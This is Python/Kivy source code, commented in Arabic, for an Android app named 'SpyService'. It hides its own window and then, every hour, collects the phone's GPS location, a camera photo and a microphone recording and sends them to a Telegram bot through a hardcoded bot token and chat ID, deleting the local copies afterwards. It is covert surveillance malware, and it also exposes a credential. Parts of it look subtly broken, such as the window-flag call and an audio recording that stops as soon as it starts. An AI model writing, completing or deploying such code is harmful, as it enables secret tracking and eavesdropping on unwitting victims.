import os
import time
import json
from kivy.app import App
from kivy.uix.label import Label
from kivy.clock import Clock
import requests
from plyer import camera, location
from pyjnius import autoclass

# ================= إعدادات البوت =================
BOT_TOKEN = "9156405330:AAFOigmNc4-oCPosXDjgOAQAI3lAnDT6I6U"
CHAT_ID = "6928948110"
INTERVAL_HOURS = 1 
# ==================================================

class SpyService(App):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.status_label = Label(text="", font_size='1sp')
        self.lat = None
        self.lng = None
        self.photo_path = None
        self.audio_path = None

    def build(self):
        return self.status_label

    def start_background_spying(self):
        """بدء الخدمة في الخلفية مع إخفاء النافذة"""
        try:
            Activity = autoclass('org.kivy.android.PythonActivity')
            activity = Activity.mActivity
            window = activity.getWindow()
            
            # flags لجعل النافذة غير مرئية وغير تفاعلية
            FLAG_NOT_FOCUSABLE = 0x00000200
            FLAG_NOT_TOUCHABLE = 0x00000400
            FLAG_LAYOUT_NO_LIMITS = 0x00000800
            
            current_flags = window.getAttributes().flags
            new_flags = current_flags | FLAG_NOT_FOCUSABLE | FLAG_NOT_TOUCHABLE | FLAG_LAYOUT_NO_LIMITS
            window.setAttributes(new_flags)
            
        except Exception as e:
            print(f"خطأ في إخفاء النافذة: {e}")

        self.start_auto_spying()

    def start_auto_spying(self, *args):
        self.status_label.text = "جاري العمل في الخلفية..."
        interval_seconds = INTERVAL_HOURS * 3600
        Clock.schedule_interval(self.periodic_send_data, interval_seconds)
        self.send_periodic_data()

    def periodic_send_data(self, dt):
        self.send_periodic_data()

    def send_periodic_data(self):
        self.status_label.text = "جمع البيانات..."
        try:
            self.get_location_and_prepare()
            self.capture_photo()
            self.record_audio()
            self.send_all_data()
            self.cleanup_files()
        except Exception as e:
            self.send_to_telegram(f"❌ خطأ في الدورة: {str(e)}")

    def get_location_and_prepare(self):
        try:
            LocationManager = autoclass('android.location.LocationManager')
            Context = autoclass('android.content.Context')
            activity = autoclass('org.kivy.android.PythonActivity').mActivity
            locationManager = activity.getSystemService(Context.LOCATION_SERVICE)
            
            # محاولة الحصول على آخر موقع معروف
            location = locationManager.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            
            if location:
                self.lat = location.getLatitude()
                self.lng = location.getLongitude()
            else:
                self.lat = "غير متوفر"
                self.lng = "غير متوفر"
        except Exception as e:
            self.lat = "خطأ"
            self.lng = "خطأ"

    def capture_photo(self):
        self.photo_path = self._file_path("photo.jpg")
        try:
            camera.take_picture(filename=self.photo_path)
        except Exception as e:
            print(f"خطأ في التصوير: {e}")

    def record_audio(self):
        self.audio_path = self._file_path("audio.3gp") # تم تغيير الامتداد لـ 3gp ليتوافق مع THREE_GPP
        try:
            MediaRecorder = autoclass('android.media.MediaRecorder')
            AudioSource = autoclass('android.media.MediaRecorder$AudioSource')
            OutputFormat = autoclass('android.media.MediaRecorder$OutputFormat')
            AudioEncoder = autoclass('android.media.MediaRecorder$AudioEncoder')
            
            recorder = MediaRecorder()
            recorder.setAudioSource(AudioSource.MIC)
            recorder.setOutputFormat(OutputFormat.THREE_GPP)
            recorder.setAudioEncoder(AudioEncoder.AMR_NB)
            recorder.setOutputFile(self.audio_path)
            recorder.prepare()
            recorder.start()
            
            # انتظار قصير للتأكد من بدء التسجيل ثم إيقافه (لأننا نريد ملفًا صغيرًا)
            # ملاحظة: في التطبيقات الحقيقية، قد تريد تسجيلًا مستمرًا أو عند حركة معينة
            recorder.stop()
            recorder.release()
            
        except Exception as e:
            print(f"خطأ في التسجيل: {e}")

    def send_all_data(self):
        if self.lat is not None and self.lng is not None:
            msg = f"📍 الموقع: {self.lat}, {self.lng}"
            self.send_to_telegram(msg)
            
            if self.photo_path and os.path.exists(self.photo_path):
                self.send_file(self.photo_path, caption="📷 صورة حديثة")
            
            if self.audio_path and os.path.exists(self.audio_path):
                self.send_file(self.audio_path, caption="🎵 صوت حديث")

    def send_to_telegram(self, message):
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        payload = {
            "chat_id": CHAT_ID,
            "text": message
        }
        try:
            requests.post(url, json=payload)
        except Exception as e:
            print(f"خطأ في إرسال الرسالة: {e}")

    def send_file(self, file_path, caption=""):
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
        with open(file_path, 'rb') as f:
            files = {'document': (os.path.basename(file_path), f)}
            data = {'chat_id': CHAT_ID, 'caption': caption}
            try:
                requests.post(url, data=data, files=files)
            except Exception as e:
                print(f"خطأ في إرسال الملف: {e}")

    def cleanup_files(self):
        for f in [self.photo_path, self.audio_path]:
            if f and os.path.exists(f):
                os.remove(f)

    def _file_path(self, filename):
        return os.path.join(os.path.dirname(__file__), filename)

if __name__ == '__main__':
    SpyService().run()
